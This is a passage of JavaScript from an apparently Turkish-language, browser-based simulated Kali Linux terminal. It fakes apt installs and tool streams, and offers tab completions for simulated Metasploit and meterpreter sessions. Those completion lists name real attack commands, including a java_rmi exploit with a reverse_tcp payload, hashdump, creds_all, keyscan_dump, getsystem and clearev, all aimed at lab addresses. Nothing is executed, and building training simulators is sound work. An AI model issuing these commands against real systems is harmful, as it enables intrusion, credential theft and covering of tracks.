            `Processing triggers for man-db (2.12.1-1) ...`,
            `[DPKG] Verifying binary integrity (/usr/bin/${esc(mainPkg)}) ... OK`
        ];

        state.activeAptTimer = null;
        state.activeStreamEl = outputBox;
        state.activeStreamOnStop = onDone || null;
        const stopBtn = document.getElementById('btn-term-stop-stream');
        if (stopBtn) stopBtn.style.display = 'inline-flex';
        state.activeStreamKind = 'apt';

        let idx = 0;
        const tick = () => {
            if (state.activeStreamKind !== 'apt') return;
            if (idx < steps.length) {
                pre.innerHTML += (idx > 0 ? '\n' : '') + steps[idx];
                const p = Math.min(100, Math.round(((idx + 1) / steps.length) * 100));
                const filled = Math.round(p / 4);
                const bar = '█'.repeat(filled) + '░'.repeat(25 - filled);
                barDiv.textContent = `Progress: [${bar}] ${p}% (${idx + 1}/${steps.length}) • ${rand(1800, 5400)} kB/s`;
                if (scrollEl) scrollEl.scrollTop = scrollEl.scrollHeight;
                idx++;
                state.activeAptTimer = setTimeout(tick, rand(420, 640));
            } else {
                pkgs.forEach(p => {
                    if (!state.installedPkgs.includes(p)) state.installedPkgs.push(p);
                });
                saveInstalled(state.installedPkgs);
                state.activeStreamKind = null;
                state.activeAptTimer = null;
                if (stopBtn) stopBtn.style.display = 'none';
                const doneEl = document.createElement('div');
                doneEl.style.cssText = 'color:#34d399;font-size:12px;font-weight:700;margin-top:4px;';
                doneEl.textContent = `done.`;
                outputBox.appendChild(doneEl);
                if (scrollEl) scrollEl.scrollTop = scrollEl.scrollHeight;
                if (typeof onDone === 'function') onDone();
            }
        };
        tick();
    }

    function handleAptConfirm(rawCmd, outputBox, scrollEl, onDone) {
        if (!state.pendingAptPkgs) return false;
        const ans = (rawCmd || '').trim().toLowerCase();
        const pkgs = state.pendingAptPkgs;
        state.pendingAptPkgs = null;
        updatePromptUI();

        if (ans === 'n' || ans === 'no' || ans === 'hayir' || ans === 'hayır') {
            outputBox.innerHTML = '<span style="color:#f87171;">Abort. (Kurulum kullanıcı tarafından iptal edildi.)</span>';
            if (typeof onDone === 'function') onDone();
            return true;
        }
        runAnimatedAptInstall(pkgs, outputBox, scrollEl, onDone);
        return true;
    }

    function handleAptCommand(rawCmd) {
        const trimmed = rawCmd.trim();
        const clean = trimmed.replace(/^sudo\s+/i, '').trim();
        const lower = clean.toLowerCase();
        if (!lower.startsWith('apt ') && !lower.startsWith('apt-get ') && !lower.startsWith('dpkg ')) return null;

        if (lower.includes('update')) {
            state.aptUpdated = true;
            return `<pre style="color:#a7f3d0;font-size:11.5px;line-height:1.45;">Get:1 http://http.kali.org/kali kali-rolling InRelease [41.2 kB]
Get:2 http://http.kali.org/kali kali-rolling/main amd64 Packages [19.8 MB]
Get:3 http://http.kali.org/kali kali-rolling/non-free amd64 Packages [198 kB]
Fetched 20.0 MB in ${rand(1,3)}.${rand(10,89)}s (6,842 kB/s)
Reading package lists... Done
Building dependency tree... Done
<span style="color:#34d399;">All packages are up to date. Artık 'sudo apt install &lt;paket&gt;' çalıştırabilirsiniz.</span></pre>`;
        }

        if (lower.includes('install ')) {
            const parts = clean.split(/\s+/);
            const idx = parts.findIndex(p => p === 'install');
            const autoYes = parts.includes('-y') || parts.includes('--yes');
            const pkgs = parts.slice(idx + 1).filter(p => !p.startsWith('-'));
            if (pkgs.length === 0) return `<span style="color:#f87171;">E: Yüklenecek paket adı belirtilmedi.</span>`;

            let toInstall = [];
            pkgs.forEach(p => {
                const pl = p.toLowerCase();
                if (pl === 'kali-tools-top10' || pl === 'all') toInstall.push(...TOP10_TOOLS);
                else toInstall.push(pl);
            });
            toInstall = Array.from(new Set(toInstall));

            if (autoYes) {
                return { __aptStreamPkgs: toInstall };
            }

            state.pendingAptPkgs = toInstall;
            updatePromptUI();
            const mb = (toInstall.length * 4.7 + 2.1).toFixed(1);
            const diskMb = (toInstall.length * 14.3 + 8.4).toFixed(1);
            return `<pre style="color:#e2e8f0;font-size:11.5px;line-height:1.45;">Reading package lists... Done
Building dependency tree... Done
Reading state information... Done
The following additional packages will be installed:
  libpcap0.8 libssl3 kali-archive-keyring
The following NEW packages will be installed:
  <span style="color:#fde047;">${esc(toInstall.join(' '))}</span>
0 upgraded, ${toInstall.length} newly installed, 0 to remove and 0 not upgraded.
Need to get ${mb} MB of archives.
After this operation, ${diskMb} MB of additional disk space will be used.
<span style="color:#fbbf24;font-weight:800;">Do you want to continue? [Y/n]</span></pre>`;
        }

        if (lower.includes('remove ') || lower.includes('purge ')) {
            const parts = clean.split(/\s+/);
            const idx = parts.findIndex(p => p === 'remove' || p === 'purge');
            const pkgs = parts.slice(idx + 1).filter(p => !p.startsWith('-'));
            if (pkgs.length === 0) return `<span style="color:#f87171;">E: Kaldırılacak paket adı belirtilmedi.</span>`;
            const expanded = expandPkgAliases(pkgs.map(p => p.toLowerCase()));
            state.installedPkgs = state.installedPkgs.filter(p => !expanded.includes(p));
            saveInstalled(state.installedPkgs);
            return `<pre style="color:#fca5a5;font-size:11.5px;line-height:1.45;">Reading package lists... Done
Building dependency tree... Done
Removing ${esc(pkgs.join(' '))} (2026.1-kali1) ...
Purging configuration files for ${esc(pkgs.join(' '))} ...
<span style="color:#fbbf24;">[-] Kaldırıldı! Bu araçlar artık EXPERT modunda kurulu değil.</span></pre>`;
        }

        if (lower.includes('list') || lower.includes('-l')) {
            return `<pre style="color:#a7f3d0;font-size:11.5px;">Kurulu Harici Araçlar (${state.installedPkgs.length}): ${state.installedPkgs.length ? esc(state.installedPkgs.join(', ')) : '(Henüz yok — sudo apt install ile kurun)'}</pre>`;
        }
        return `<span style="color:#94a3b8;">Kullanım: sudo apt update | sudo apt install &lt;araç&gt; | sudo apt install kali-tools-top10</span>`;
    }

    function checkExpertPermission(rawCmd) {
        if (state.termMode !== 'expert') return null;
        if (state.mode) return null; // already inside an installed subshell
        const clean = rawCmd.trim().toLowerCase().replace(/^sudo\s+/, '').replace(/^powershell\s+/, '').replace(/^\.\//, '');
        const bin = clean.split(/\s+/)[0] || '';
        if (!bin || CORE_BUILTINS.has(bin)) return null;
        if (state.installedPkgs.includes(bin) || state.installedPkgs.includes('all')) return null;

        return `<pre style="color:#fca5a5;font-size:12px;line-height:1.5;">bash: ${esc(bin)}: command not found
<span style="color:#fbbf24;">[💀 EXPERT MODU] '${esc(bin)}' henüz bu sıfır Kali konteynerine kurulmamış!</span>
<span style="color:#7dd3fc;">Kurmak için: <code>sudo apt update</code> ardından <code>sudo apt install ${esc(bin)}</code></span>
<span style="color:#64748b;">(Tüm popüler araçlar için: <code>sudo apt install kali-tools-top10</code>)</span></pre>`;
    }

    function detectContinuousStream(rawCmd) {
        const lower = rawCmd.trim().toLowerCase();
        const clean = lower.replace(/^sudo\s+/, '');
        const bin = clean.split(/\s+/)[0] || '';
        if (state.mode === 'bettercap') {
            if (lower === 'net.sniff on') return 'bettercap-sniff';
            if (lower === 'arp.spoof on') return 'bettercap-arp';
            if (lower === 'wifi.recon on') return 'bettercap-wifi';
            return null;
        }
        if (bin === 'tshark' || bin === 'tcpdump') return bin;
        if (bin === 'hping3') return 'hping3';
        if (bin === 'arpspoof' || bin === 'ettercap') return 'arpspoof';
        if (bin === 'responder') return 'responder';
        if (bin === 'airodump-ng') return 'airodump';
        if (bin === 'ping' && !lower.includes(' -c ')) return 'ping';
        return null;
    }

    function getSubshellCompletions(prefix) {
        const lower = (prefix || '').toLowerCase();
        if (state.mode === 'bettercap') {
            return ['net.probe on', 'net.probe off', 'net.show', 'arp.spoof on', 'net.sniff on', 'wifi.recon on', 'wifi.show', 'help', 'exit'].filter(c => c.startsWith(lower));
        }
        if (state.mode === 'msf') {
            return [
                'search java_rmi',
                'use exploit/multi/misc/java_rmi_server',
                'set PAYLOAD java/meterpreter/reverse_tcp',
                'set PAYLOAD java/meterpreter/bind_tcp',
                'set RHOSTS 10.10.1.5',
                'set LHOST 192.168.1.105',
                'show options',
                'show payloads',
                'exploit',
                'run',
                'sessions -l',
                'help',
                'exit'
            ].filter(c => c.toLowerCase().startsWith(lower));
        }
        if (state.mode === 'meterpreter') {
            return ['sysinfo', 'getuid', 'getpid', 'getsystem', 'load kiwi', 'creds_all', 'hashdump', 'migrate 3912', 'ps', 'ifconfig', 'arp', 'netstat', 'run autoroute -s 10.10.2.0/24', 'run post/multi/recon/local_exploit_suggester', 'portfwd add -l 3389 -p 3389 -r 10.10.2.10', 'keyscan_start', 'keyscan_dump', 'download lab_flag.txt', 'upload linpeas.sh', 'screenshot', 'clearev', 'pwd', 'ls', 'shell', 'background', 'help', 'exit'].filter(c => c.startsWith(lower));
        }
        if (state.mode === 'msf_shell') {
            return ['whoami', 'id', 'uname -a', 'hostname', 'ip a', 'ls -la', 'cat /etc/issue', 'exit'].filter(c => c.startsWith(lower));
        }
        if (state.mode === 'mysql') {
            return ['SHOW DATABASES;', 'SHOW TABLES;', 'SELECT * FROM operators;', 'exit'].filter(c => c.toLowerCase().startsWith(lower));
        }
        if (state.mode === 'redis') {
            return ['PING', 'KEYS *', 'INFO', 'exit'].filter(c => c.toLowerCase().startsWith(lower));
        }
        return [];
    }

    function recordLastResult(cmd, outHtml) {
        if ((cmd || '').trim().toLowerCase().startsWith('ai')) return;
        state.lastCmd = cmd || '';
        state.lastOutPlain = stripHtml(outHtml || '');
    }

    function exportTabState() {
        return {
            mode: state.mode,
            cwd: state.cwd,
            msfModule: state.msfModule,
            msfFullModule: state.msfFullModule,
            msfPayload: state.msfPayload,
            msfRhost: state.msfRhost,
            msfRport: state.msfRport,
            msfLhost: state.msfLhost,
            msfLport: state.msfLport,
            msfSessionOpen: state.msfSessionOpen
        };
    }

    function importTabState(ts) {
        const s = ts || {};
        state.mode = s.mode || null;
        state.cwd = s.cwd || '/home/kali';
        state.msfModule = s.msfModule || null;
        state.msfFullModule = s.msfFullModule || null;
        state.msfPayload = s.msfPayload || null;
        state.msfRhost = s.msfRhost || '10.10.1.5';
        state.msfRport = s.msfRport || '1099';
        state.msfLhost = s.msfLhost || '192.168.1.105';
        state.msfLport = s.msfLport || '4444';
        state.msfSessionOpen = !!s.msfSessionOpen;
        updatePromptUI();
    }

    global.KaliLiveEngine = {
        exportTabState,
        importTabState,
        handleActiveSubshell,
        handleVfsCommand,
        handleAptCommand,
        handleAptConfirm,
        runAnimatedAptInstall,
        recordLastResult,
        isAwaitingAptConfirm: () => !!state.pendingAptPkgs,
        checkExpertPermission,
        applyPipeFilter,
        generateDynamicOutput,
        getEchoPromptHtml,
        updatePromptUI,
        getSubshellCompletions,
        setTermMode,
        setTermColor,
        getTermMode: () => state.termMode,
        detectContinuousStream,
        startLiveStream,
        startSpinWorld,
        renderBinaryGlobeFrame,
        stopLiveStream,
        isStreamRunning: () => !!(state.activeStreamTimer || state.activeAptTimer),
        isSubshellActive: () => !!state.mode
    };
})(window);
